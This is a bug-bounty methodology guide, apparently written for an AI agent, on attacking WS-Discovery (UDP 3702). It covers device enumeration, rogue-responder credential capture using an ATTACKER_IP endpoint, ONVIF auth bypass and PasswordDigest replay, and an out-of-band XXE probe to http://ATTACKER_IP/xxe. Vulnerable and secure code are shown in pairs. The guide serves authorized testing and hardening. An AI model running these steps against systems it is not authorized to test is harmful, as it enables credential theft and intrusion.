---
technology: "WS-Discovery (WSD)"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "rewritten from HackTricks (3702-udp-pentesting); enrichment supplements web-verified 2026-12-03 against CISA/Akamai/nmap/wsdd primary sources and current-year ONVIF-device advisories"
family: network-services
layer: "SOAP-over-UDP multicast discovery (UDP 3702; IPv4 multicast 239.255.255.250, IPv6 ff02::c; OASIS WS-Discovery)"
status: "upstream-only — bucket-2 new-unit, zero corpus evidence by design"
ht-source:
  - "rewritten from HackTricks (src/network-services-pentesting/3702-udp-pentesting-ws-discovery.md), CC BY-NC 4.0, accessed 2026-11-13"
provenance: "upstream-only: rewritten from HackTricks per the third-party-reference rule; reflection/amplification facts verified against the Axis Communications security advisory 'DDoS attacks using WS Discovery' (Sept 2019) and CISA alert TA14-017A (WS-Discovery bandwidth amplification factor listed as 10 to 500; Akamai-reported 2019 in-the-wild WSD attacks); NSE script names verified against nmap.org nsedoc (wsdd-discover, broadcast-wsdd-discover). Zero corpus evidence by design (new-unit wave 3, 2026-11-13). Enrichment 2026-12-03 (v1.1): expanded toward the FastAPI methodology standard — added a 'where the money is' triage table, VULNERABLE/SECURE code pairs for the responder/client/XML layers, scope-and-noise discipline, a current-year ONVIF-pivot CVE table, and a falsifiable-claims coverage closeout. Web-verified: CISA TA14-017A (amplification 10–500, WSD added in the 2019-12-18 update); Akamai 'WSD attacks hitting 35 Gbps' (Sept 2019, ~15,300% amplification); nmap nsedoc wsdd-discover/broadcast-wsdd-discover; christgau/wsdd(8) man page (udp/3702 multicast 239.255.255.250 / ff02::c, tcp/5357 transfer); current-year ONVIF-device advisories reachable via the XAddr (CVE-2025-8065 TP-Link Tapo ONVIF parser overflow, CVE-2025-31700 Dahua ONVIF Host-header RCE, CVE-2025-65856 Xiongmai ONVIF no-auth, CVE-2026-88278 GeoVision ONVIF PasswordDigest replay). Companion overview tech/ws-discovery/ws-discovery.md was absent at enrichment time; cross-links point to it for when it lands."
last-refresh: 2026-12-03
---

# WS-Discovery (3702/udp) — device discovery and reflection

Target model: the Web Services Dynamic Discovery protocol — SOAP over
UDP multicast — by which cameras, printers, and Windows services
announce and find each other on a LAN. UDP 3702, multicast group
`239.255.255.250` (IPv4) / `ff02::c` (IPv6). You meet it in ONVIF camera
fleets, network printers, Windows WSD/WCF services, and embedded/IoT
devices. It is the SOAP cousin of SSDP in [[upnp]]: a chatty,
pre-auth, directory-service-by-design protocol that leaks inventory and
management endpoints to anyone who can send a Probe — and, when
wrongly exposed to the internet, a reflection/amplification DDoS
reflector.

The protocol's four message types are all you need: **Hello** on join,
**Bye** on leave, **ProbeMatch** answering a discovery **Probe**,
**ResolveMatch** answering a **Resolve** (name→address). The offensive
value is in what a ProbeMatch carries:

- **Types** — device/service class (`dn:NetworkVideoTransmitter` for
  cameras, `wprt:PrintDeviceType` for printers, `pub:Computer` for
  Windows hosts)
- **Scopes** — metadata: model/hardware family, MAC addresses, ONVIF
  profiles, roles, location-like and asset labels
- **XAddrs** — the follow-up management endpoint, typically the
  HTTP(S) SOAP URL you actually attack next (e.g. an ONVIF
  `http://<device>/onvif/device_service`)

The single most useful sentence for this protocol: **WS-Discovery is not
the vulnerability — it is the map.** A Probe is pre-auth and unsigned, so
anyone on the segment gets the inventory and the management endpoints for
free; the payouts are almost always one hop away, at the XAddr the
ProbeMatch hands you. Treat discovery as reconnaissance that is nearly
always in scope and nearly always noise-free, and spend your real effort
on the endpoints it reveals.

### Where the money is (triage priority)

| Priority | Class | WS-Discovery shape | Typical severity |
|---|---|---|---|
| 1 | **Pivot to the XAddr** — auth bypass / replay / RCE on the device the ProbeMatch points at (ONVIF camera, printer, WCF/WSDAPI host) | `XAddrs` → `…/onvif/device_service`, printer SOAP/IPP, `http://host:5357/<uuid>` | High–Critical |
| 2 | **Rogue responder / endpoint spoofing** — answer multicast Probes faster than the real device, advertise attacker `XAddrs`; management platform auto-connects and reuses credentials | flat L2 segment + auto-discovery client | High (credential capture / onboarding redirect) |
| 3 | **Inventory / recon leak** — pre-auth `Types`/`Scopes`/`XAddrs` census: model, firmware family, MAC, role, location labels | any reachable Probe (multicast or unicast) | Info–Medium (enables 1, 2, and default-cred targeting) |
| 4 | **Reflection / amplification exposure** — internet-reachable UDP 3702 answers spoofed-source Probes | 3702/udp exposed at the edge | Medium (segmentation/hardening) → High in an assessment |
| 5 | **XML/SOAP parser abuse on the WSD listener** — XXE, oversized/malformed Probe, entity expansion against the device's SOAP stack | device answers crafted Probe/SOAP | varies (Info DoS → disclosure, device-specific) |

Phases 1–2 build the inventory; Phase 3 and the new **Phase 5 pivot** are
where the payouts are; Phase 4 is the exposure/DDoS angle, usually a
segmentation finding in a bounty context. Work them in order on a fresh
segment.

### Scope and noise discipline (read before you send a single Probe)

The whole attraction of WS-Discovery is that it is quiet — one unicast or
multicast Probe is a single small UDP datagram, and the honest version of
this methodology never leaves that register. What **not** to do:

- **Do not run the amplification itself.** Never send spoofed-source
  Probes to demonstrate reflection (Phase 4). The finding is the
  *exposure* — an internet-reachable 3702 that answers a normal,
  own-source Probe — not a DDoS you generated. Spoofing attacks a third
  party and is out of scope in every bounty program.
- **Do not flood the responder.** A rogue-responder test (Phase 3) needs
  one or two spoofed-XAddr answers aimed at a client you control, not a
  race against production devices at volume.
- **Do not fuzz device SOAP stacks blindly.** Embedded ONVIF/printer
  firmware crashes easily (see the parser CVEs in the table below); a
  single malformed Probe to confirm a known pattern is evidence, a fuzzer
  loop is an outage. Gate any parser probe as state-changing.
- **Discovery is near-universally in scope; the pivot is not always.**
  Enumerating devices with a Probe is passive-class recon. Logging into
  the ONVIF/printer/WCF endpoint, replaying a captured token, or changing
  device state are active actions — confirm they are in the program's
  rules of engagement before you touch the XAddr.

Every technique below is single-request, low-volume, and evidence-first.

## Phase 1 — Discover devices

**Precondition:** L2 reachability to the target segment (multicast does
not route), or a list of host IPs you can reach by unicast UDP 3702.
**Goal:** a table of `device → Types → XAddrs → Scopes`, which is the
input to every later phase. **Evidence to capture:** the raw ProbeMatch
XML (or the NSE output) per device, with timestamp and source IP — the
XAddr and Scopes are what you quote in a report.

```bash
nmap -sU -p 3702 --script wsdd-discover 198.51.100.10     # one known host
sudo nmap --script broadcast-wsdd-discover                 # whole L2 segment via multicast
```

`wsdd-discover` (portrule, safe/default categories) also surfaces
published WCF web services (.NET 4.0+) on Windows hosts — often the
only visible trace of an internal .NET service. Output shape:

```text
3702/udp open|filtered unknown
| wsdd-discover:
|   Devices
|     Message id: 39a2b7f2-fdbd-690c-c7c9-<uuid>
|     Address: http://198.51.100.116:50000
|_    Type: Device wprt:PrintDeviceType
```

The `XAddrs` line is the deliverable: it tells you where to pivot —
ONVIF device service (then RTSP/media profiles and camera auth),
printer SOAP/IPP admin endpoints ([[jetdirect]] owns the printer
surface), or the Windows WCF HTTP service.

Multicast does not cross routed segments: a device two VLANs away is
invisible to `broadcast-wsdd-discover`. Once you can guess the subnet,
send the **same Probe unicast** to UDP 3702 per host — devices answer
unicast Probes the same way, which makes routed-environment sweeps
work.

Manual Probe when you want the raw XML (trim the Types element to the
class you're hunting; cameras answer `dn:NetworkVideoTransmitter`,
printers expose `tds:Device`/`wprt:PrintDeviceType`):

```python
import socket, uuid
probe = f'''<?xml version="1.0" encoding="UTF-8"?>
<e:Envelope xmlns:e="http://www.w3.org/2003/05/soap-envelope"
 xmlns:w="http://schemas.xmlsoap.org/ws/2004/08/addressing"
 xmlns:d="http://schemas.xmlsoap.org/ws/2005/04/discovery"
 xmlns:dn="http://www.onvif.org/ver10/network/wsdl">
<e:Header><w:MessageID>uuid:{uuid.uuid4()}</w:MessageID>
<w:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</w:To>
<w:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</w:Action>
</e:Header><e:Body><d:Probe>
<d:Types>dn:NetworkVideoTransmitter</d:Types>
</d:Probe></e:Body></e:Envelope>'''.encode()
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 1)
s.bind(("0.0.0.0", 0)); s.settimeout(3)
s.sendto(probe, ("239.255.255.250", 3702))
while True:
    try:
        data, addr = s.recvfrom(65535)
        print(addr[0], data.decode(errors="ignore"))
    except TimeoutError:
        break
```

Passive alternative on a segment you can sniff:

```bash
sudo tcpdump -ni eth0 udp port 3702
sudo tshark -i eth0 -f "udp port 3702" -Y 'xml.tag == "d:ProbeMatch" || xml.tag == "wsdd:ProbeMatch"'
```

**Decision point — multicast silence is not absence.** If
`broadcast-wsdd-discover` returns nothing, do not conclude "no WSD here":

- You may be on a VLAN with multicast suppressed, or the devices are a
  routed hop away. **Switch to unicast** — the Python Probe above answers
  the same ProbeMatch when sent to a host's `239.255.255.250` replaced by
  its unicast address on UDP 3702, which is the standard way to sweep a
  routed estate per-host.
- Windows hosts and WSD printers may be quiet until they see a Probe
  whose `Types` matches their class (`pub:Computer`, `wprt:PrintDeviceType`,
  `tds:Device`). Re-issue the Probe with a **wildcard `Types`** (empty
  `<d:Types/>` or omit it) to catch everything on the segment.
- The NSE `wsdd-discover` script has historically mis-parsed some ONVIF
  responses (nmap issue #3123, fixed May 2025) — if a device answers on
  the wire (tcpdump shows a ProbeMatch) but NSE prints nothing, trust the
  packet capture and parse the XML yourself.

**Windows / WSDAPI note.** For Windows WSD devices and printers the XAddr
usually points at the WSDAPI *transfer* endpoint on **TCP 5357**
(`http://host:5357/<uuid>`), where a `Get`/`GetMetadata` SOAP call
returns device metadata (model, firmware, hosted services) — the
Windows analogue of the ONVIF `device_service`. That is a second,
TCP-side enumeration surface the UDP Probe hands you the address for.

## Phase 2 — Read the leak

Even where nothing is directly exploitable, `Scopes` is free
inventory: vendor/model families, MAC addresses, product roles, asset
naming and location labels — input for password-spray prioritization,
default-credential targeting per model, and firmware-version hunting.
A WS-Discovery census of a camera-heavy estate is usually the fastest
way to split ONVIF cameras from printers from Windows hosts before
touching any of them.

Pull these four fields out of every ProbeMatch and treat them as the
report deliverable:

```bash
# from a saved ProbeMatch (probe.xml), extract the pivot-relevant fields
xmllint --xpath '//*[local-name()="XAddrs"]/text()' probe.xml   # management endpoint(s)
xmllint --xpath '//*[local-name()="Types"]/text()'  probe.xml   # device class
xmllint --xpath '//*[local-name()="Scopes"]/text()' probe.xml   # model/MAC/role/location metadata
```

- **XAddrs** → the Phase 5 target. Multiple XAddrs (IPv4 + IPv6 +
  link-local) are common; note all of them, because an ACL may cover one
  and not another.
- **Scopes** → map model and firmware family to known default
  credentials and the CVE table below *before* sending a single login.
  `onvif://www.onvif.org/hardware/<model>` and
  `onvif://www.onvif.org/name/<label>` are the high-value scope URIs.
- **MAC prefix** (often in Scopes) → vendor OUI, which corroborates the
  model and seeds default-credential selection.

**Evidence to capture:** the verbatim ProbeMatch XML plus the derived
`device/model/firmware/XAddr` table. Report framing for this phase alone
is "unauthenticated inventory disclosure of the device estate
(management endpoints, models, MACs) to any host on the segment" —
Info-to-Medium on its own, and the justification for everything that
follows.

## Phase 3 — Rogue responder / impersonation

In a flat network, nothing authenticates a ProbeMatch. A rogue host can
answer multicast Probes faster than the real devices and advertise
attacker-controlled `XAddrs` — effective against management platforms
that auto-discover devices and then connect to whatever endpoint they
were handed. Test the three trust questions: does the client take the
**first responder**, does it validate the endpoint's identity, does it
**reuse credentials automatically** against the advertised service?
Each yes upgrades this from prank to credential capture or onboarding
redirect.

The root cause is a client that trusts an unauthenticated XAddr and then
connects — with credentials — to whatever it was handed:

```python
# VULNERABLE — auto-discovery onboarding: first responder wins, no identity
# check, platform credentials replayed at the advertised endpoint
def onboard_discovered_device(probe_match):
    xaddr = probe_match["XAddrs"][0]            # attacker controls this
    client = OnvifClient(xaddr)
    client.authenticate(PLATFORM_USER, PLATFORM_PASS)   # creds sent to attacker
    register_device(client.get_device_information())

# SECURE — endpoint is validated before any credential leaves the platform
def onboard_discovered_device(probe_match):
    xaddr = probe_match["XAddrs"][0]
    host = urlparse(xaddr).hostname
    if ipaddress.ip_address(host) not in EXPECTED_DEVICE_SUBNET:   # pin to the mgmt VLAN
        raise UntrustedEndpoint(xaddr)
    if probe_match["EndpointReference"] not in KNOWN_DEVICE_UUIDS: # pin the device identity
        raise UnknownDevice(probe_match["EndpointReference"])
    client = OnvifClient(xaddr, verify_tls=True)   # and prefer HTTPS XAddrs with pinned certs
    client.authenticate(PLATFORM_USER, PLATFORM_PASS)
    register_device(client.get_device_information())
```

**How to test it safely:** stand up a listener you control, answer a
Probe for the target device class with an XAddr pointing at
`http://ATTACKER_IP:8080/onvif/device_service`, and watch what the
management platform does. **Evidence:** a single captured request from
the platform to your endpoint — especially one carrying a WS-Security
`UsernameToken`, a `Basic`/`Digest` header, or a cookie — is the proof.
You do not need to flood or race production devices to demonstrate the
trust gap; one answer and one inbound connection is the finding. Capture
the credential material redacted, and note whether the platform reused a
*shared* credential (one compromise → whole fleet) or a per-device one.

## Phase 4 — Reflection / amplification (internet-facing 3702)

An internet-exposed UDP 3702 is a spoofed-source reflector: the
attacker sends Probes with the victim's source address; devices reply
with ProbeMatches to the victim. Verified numbers: CISA alert TA14-017A
lists WS-Discovery with a bandwidth amplification factor of **10 to
500** (Akamai reported in-the-wild WSD reflection attacks in September
2019, tens of Gbps); the Axis advisory (Sept 2019) notes their ONVIF
devices answer spoofed WS-Discovery requests with **WS-Discovery
enabled by default regardless of whether the ONVIF API is used**.

Akamai's September 2019 analysis measured real-world WSD reflection at up
to **~15,300%** of the request byte size and a **35 Gbps** attack in the
wild — so CISA's "10 to 500" is a conservative lower bound, not a ceiling.

**Confirm exposure without running the attack.** The finding is reachable
3702 that answers a *normal, own-source* Probe from the internet — never
a spoofed-source test. One datagram:

```bash
# single own-source Probe to a scoped, authorized internet host; a
# ProbeMatch back = the device is an open reflector and badly segmented
nmap -sU -p 3702 --script wsdd-discover 198.51.100.10
# or the raw Probe from Phase 1 sent unicast to the host (not multicast)
```

A reply is sufficient evidence. Do **not** craft the victim's source
address; that is the attack, not the test, and it is out of scope.

The code-level root cause is a responder that answers any source with no
rate limit and no locality check:

```python
# VULNERABLE — answers every Probe, any source, unlimited rate:
# a spoofed-source Probe is reflected straight at the victim
def handle_probe(data, addr):
    if is_probe(data):
        sock.sendto(build_probe_match(), addr)   # addr is attacker-spoofable

# SECURE — only answer Probes arriving on the multicast group from the
# local subnet, and rate-limit per source
def handle_probe(data, addr, *, dst_group):
    if dst_group != "239.255.255.250":           # ignore unicast-spoofed Probes
        return
    if ipaddress.ip_address(addr[0]) not in LOCAL_SUBNET:
        return
    if not rate_limiter.allow(addr[0]):
        return
    sock.sendto(build_probe_match(), addr)
```

At the device level the equivalent mitigations are **IP filtering**,
**disabling WSD** where the vendor supports it, and never exposing
3702/udp past the edge. Note the Axis advisory's key fact: on many ONVIF
cameras WS-Discovery is **enabled by default regardless of whether the
ONVIF API is used**, so "we don't use ONVIF" is not a reason the reflector
is closed — verify, don't assume.

From a pentest perspective, internet-reachable 3702 is less "DDoS
finding" and more a segmentation finding: the device is badly exposed,
sits in a fleet (cameras/IoT) with weak hardening, and the same
exposure almost always includes the management interfaces the XAddrs
would list. Report: block/never expose UDP 3702 at the edge; on-device
mitigations are IP filtering or disabling WSD where the vendor
supports it.

## Phase 5 — Pivot: attack the XAddr (the money phase)

Goal: everything above produced an endpoint; this is where it becomes a
finding. The XAddr is an ordinary HTTP(S) SOAP service — for ONVIF
cameras `…/onvif/device_service`, for Windows WSD devices
`http://host:5357/<uuid>`, for printers a SOAP/IPP admin surface
([[jetdirect]] owns the deep printer work). **Precondition:** the pivot
(logging in, replaying tokens, reading metadata) must be in the
program's rules of engagement — discovery is near-universally in scope,
the login is not.

### 5.1 ONVIF: the unauthenticated foothold

Two ONVIF operations are specified to work **without** authentication so
clients can bootstrap, and both are reconnaissance:

```bash
# GetSystemDateAndTime is unauthenticated by spec (clients need the
# device clock to build a PasswordDigest) — it also leaks timezone/uptime
curl -s http://198.51.100.116/onvif/device_service \
  -H 'Content-Type: application/soap+xml' --data-binary @getdatetime.xml
```

Decision point: if the device answers *authenticated* operations
(`GetDeviceInformation`, `GetUsers`, `GetStreamUri`) with **no**
`UsernameToken` at all, you have a missing-auth finding on the device
itself — the live shape of **CVE-2025-65856** (Xiongmai ONVIF stack:
WS-Security not enforced on dozens of endpoints). Confirm by sending the
authenticated call with an empty Security header and checking for a 200
with real data instead of a SOAP `NotAuthorized` fault.

### 5.2 WS-Security UsernameToken: the digest and its replay flaw

ONVIF auth is a WS-Security `UsernameToken` `PasswordDigest`:

```text
PasswordDigest = Base64( SHA1( Nonce_bytes + Created_UTC + Password ) )
```

The security of that construction rests entirely on the device
**rejecting a reused `Nonce`/`Created` pair**. Where it does not, a
`PasswordDigest` captured once (sniffed on a flat segment, or lifted from
an app) is replayable indefinitely without ever knowing the password —
the live shape of **CVE-2026-88278** (GeoVision ONVIF PasswordDigest
replay: no nonce/freshness enforcement). Test it with a single replay of
a known-good token and watch for a second 200.

```python
# VULNERABLE — device accepts any well-formed digest, never tracks nonces
def check_auth(user, nonce, created, digest):
    expected = b64(sha1(nonce + created.encode() + USERS[user].encode()))
    return digest == expected          # a captured (nonce,created,digest) replays forever

# SECURE — reject stale timestamps and remembered nonces (anti-replay)
def check_auth(user, nonce, created, digest):
    if abs(now() - parse(created)) > timedelta(minutes=5):   # clock-skew window
        return False
    if seen_nonce(nonce):                                    # one-time use
        return False
    remember_nonce(nonce, ttl=minutes(5))
    expected = b64(sha1(nonce + created.encode() + USERS[user].encode()))
    return hmac_compare(digest, expected)
```

**Evidence:** the two requests (original + replay) and both 200
responses, with the credential material redacted. One replay is the
proof; do not loop.

### 5.3 Device parser abuse (gate as state-changing)

The XAddr's SOAP parser is embedded firmware and historically fragile.
Current-year examples: **CVE-2025-8065** (TP-Link Tapo ONVIF XML parser
buffer overflow → unauthenticated LAN DoS) and **CVE-2025-31700** (Dahua
ONVIF handler mis-parses the `Host` header into an unbounded stack copy →
unauthenticated RCE). These are reached through exactly the endpoint the
ProbeMatch advertised. A **single** crafted request to confirm a known,
published pattern is evidence; anything resembling a fuzzing loop is an
outage and is out of scope. Capture the request, the device's response or
crash symptom, and the firmware/build string from `GetDeviceInformation`
(or the Scopes) that establishes the version is in range.

The recurring code-level flaw across SOAP-speaking XAddrs is XML External
Entity processing — the device parses the SOAP body with a DTD loader
enabled, so a request body can read local files or make the device issue
an outbound request (SSRF/OOB):

```python
# VULNERABLE — default parser resolves external entities in the SOAP body
tree = lxml.etree.fromstring(soap_body)      # DTD + external entities ON

# SECURE — forbid DTDs and entity resolution before parsing untrusted SOAP
parser = lxml.etree.XMLParser(resolve_entities=False, no_network=True,
                              load_dtd=False, dtd_validation=False)
tree = lxml.etree.fromstring(soap_body, parser)
```

Probe it out-of-band: a SOAP body whose entity points at
`http://ATTACKER_IP/xxe` and a single inbound hit on your listener is the
non-destructive PoC — no file exfiltration needed to prove the parser
resolves entities.

## Tool appendix (prose)

nmap NSE wsdd-discover and broadcast-wsdd-discover; plain Python/Scapy
for unicast Probe sweeps; tcpdump/tshark filters above for passive
collection. Follow-on surfaces: ONVIF/RTSP tooling for cameras (no
dedicated vault unit yet — generic SOAP/HTTP tooling applies), printer
enumeration under [[jetdirect]], and the SSDP/UPnP methodology in
[[upnp]] for the multicast-discovery attack class as a whole.

On the responder side, the christgau `wsdd` daemon (and `wsdd2`) is the
Linux implementation you will meet in the wild — it makes Samba/NAS hosts
discoverable to Windows (which dropped the SMBv1 browser from 1709
onward). Its man page is the authority on the exact ports to expect:
udp/3702 multicast `239.255.255.250` (IPv4) / `ff02::c` (IPv6) plus
tcp/5357 for the transfer/metadata exchange. A `wsdd` instance answering
on an internet-facing interface is the same exposure finding as any other
3702 reflector.

## Verified CVE quick table (current-year, XAddr-reachable)

WS-Discovery itself has no protocol CVE — the payouts live at the XAddr
it hands you. These are current-year, device-side advisories reached
through exactly that endpoint; fingerprint the model/firmware from
Phase 2 Scopes and `GetDeviceInformation` before asserting a match.

| Target / layer | CVE | Problem (attacker view) | Reached via |
|---|---|---|---|
| Dahua ONVIF handler (Hero C1 / IPC-1XXX/2XXX/WX, builds < 2025-04-16) | CVE-2025-31700 | Unauthenticated stack buffer overflow: the ONVIF handler mis-parses the `Host` header into an unbounded `strncpy`, overwriting the return address → RCE (CWE-120, CVSS 8.1) | XAddr `…/onvif/device_service` |
| TP-Link Tapo C200 V3 ONVIF | CVE-2025-8065 | Buffer overflow in the ONVIF XML parser; crafted SOAP from an unauthenticated LAN peer crashes the device (DoS, CWE-120) | XAddr ONVIF endpoint |
| Xiongmai XM530 ONVIF stack | CVE-2025-65856 | WS-Security not enforced on dozens of ONVIF operations — unauthenticated SOAP calls to endpoints that should require a `UsernameToken` (researcher-scored critical; companion CVE-2025-65857 = hardcoded RTSP creds) | XAddr ONVIF endpoint |
| GeoVision GV-LPC2011/2211 ONVIF | CVE-2026-88278 | WS-Security `UsernameToken` freshness/nonce not enforced → a captured `PasswordDigest` replays indefinitely without the password | XAddr ONVIF endpoint |

Older context, one line each: the amplification story is CISA TA14-017A
(WSD added 2019-12-18, amplification 10–500) plus Akamai's Sept-2019
in-the-wild 35 Gbps / ~15,300% measurement — a decade-stable *exposure*
class, not a fresh technique. The reusable move is the method: Probe →
read Scopes → map model+firmware to this table → one confirming request.
Audit the *deployed* firmware build, not the marketing model name;
vendors ship the same model with patched and unpatched firmware.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as
claims you actively tried to *disprove* on this segment; a claim you
attacked and could not break is evidence, a ticked checklist is not. For
each, record the method, the Probe/response captured, and the boundary
you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated Probe discloses the device inventory | no host on the segment answers a multicast *or* unicast Probe (and tcpdump confirms silence, not just NSE) |
| A device answers an authenticated ONVIF op with no/empty `UsernameToken` | every authenticated operation returns a `NotAuthorized` SOAP fault without a valid digest (5.1) |
| A captured `PasswordDigest` replays | a replayed `(Nonce,Created,digest)` is rejected as stale/seen (5.2) |
| A management platform connects to an attacker-advertised XAddr | the platform ignores the rogue responder, or validates endpoint/identity before sending credentials (Phase 3) |
| The XAddr SOAP parser resolves external entities | an out-of-band entity in a SOAP body produces no inbound hit on your listener (5.3) |
| UDP 3702 is reachable from outside the segment/edge | an own-source Probe from off-segment / the internet gets no ProbeMatch (Phase 4) |
| The device/firmware is in range of a table CVE | the build string from `GetDeviceInformation`/Scopes post-dates the vendor fix |

The one claim you can rarely close from outside the LAN: whether WSD
traffic crosses a segment an attacker can sniff (the precondition for the
Phase 3 credential capture and PasswordDigest replay). Name it as a
segmentation requirement on the customer, not a property of any single
device.

## References

- CISA alert TA14-017A, UDP-based amplification attacks (WS-Discovery added 2019-12-18, amplification factor 10–500) — https://www.cisa.gov/ncas/alerts/TA14-017A
- Akamai, "New DDoS Vector Observed in the Wild: WSD attacks hitting 35 Gbps" (Sept 2019, ~15,300% amplification, port 3702, 239.255.255.250) — https://www.akamai.com/blog/security/new-ddos-vector-observed-in-the-wild-wsd-attacks-hitting-35gbps
- Shadowserver, Accessible WS-Discovery Service Report (block 3702/udp from the internet) — https://www.shadowserver.org/what-we-do/network-reporting/accessible-ws-discovery-service-report/
- nmap NSE, broadcast-wsdd-discover (multicast WSD + published WCF services) — https://nmap.org/nsedoc/scripts/broadcast-wsdd-discover.html
- nmap NSE, wsdd-discover (unicast UDP 3702) — https://nmap.org/nsedoc/scripts/wsdd-discover.html
- nmap issue #3123, wsdd-discover not showing ONVIF endpoints (parsing fix, 2025) — https://github.com/nmap/nmap/issues/3123
- christgau/wsdd — WSD host daemon for Samba/Linux; wsdd(8) man page documents udp/3702 multicast + tcp/5357 — https://github.com/christgau/wsdd and https://man.archlinux.org/man/wsdd.8.en
- NVD, CVE-2025-31700 (Dahua ONVIF Host-header stack overflow, unauthenticated RCE) — https://nvd.nist.gov/vuln/detail/CVE-2025-31700
- Bitdefender Labs, "Vulnerabilities Identified in Dahua Hero C1 Smart Cameras" (CVE-2025-31700 analysis) — https://www.bitdefender.com/en-us/blog/labs/vulnerabilities-identified-in-dahua-hero-c1-smart-cameras
- GitHub Advisory GHSA-5r97-vg42-wrjj, CVE-2025-8065 (TP-Link Tapo C200 ONVIF XML parser buffer overflow) — https://github.com/advisories/GHSA-5r97-vg42-wrjj
- CVE-2025-65856 (Xiongmai XM530 ONVIF missing WS-Security enforcement) — https://luismirandaacebedo.github.io/CVE-2025-65856/
- CVE-2026-88278 (GeoVision GV-LPC2011/2211 ONVIF WS-Security PasswordDigest replay) — https://hol.org/guard/security/cves/CVE-2026-88278-gv-lpclpc20112211-onvif-ws-security
- ONVIF WS-UsernameToken / PasswordDigest formula and GetSystemDateAndTime-unauthenticated behavior (field notes) — https://yurichev.com/blog/ONVIF/ and https://docs.edgexfoundry.org/3.1/microservices/device/services/device-onvif-camera/supplementary-info/onvif-user-authentication
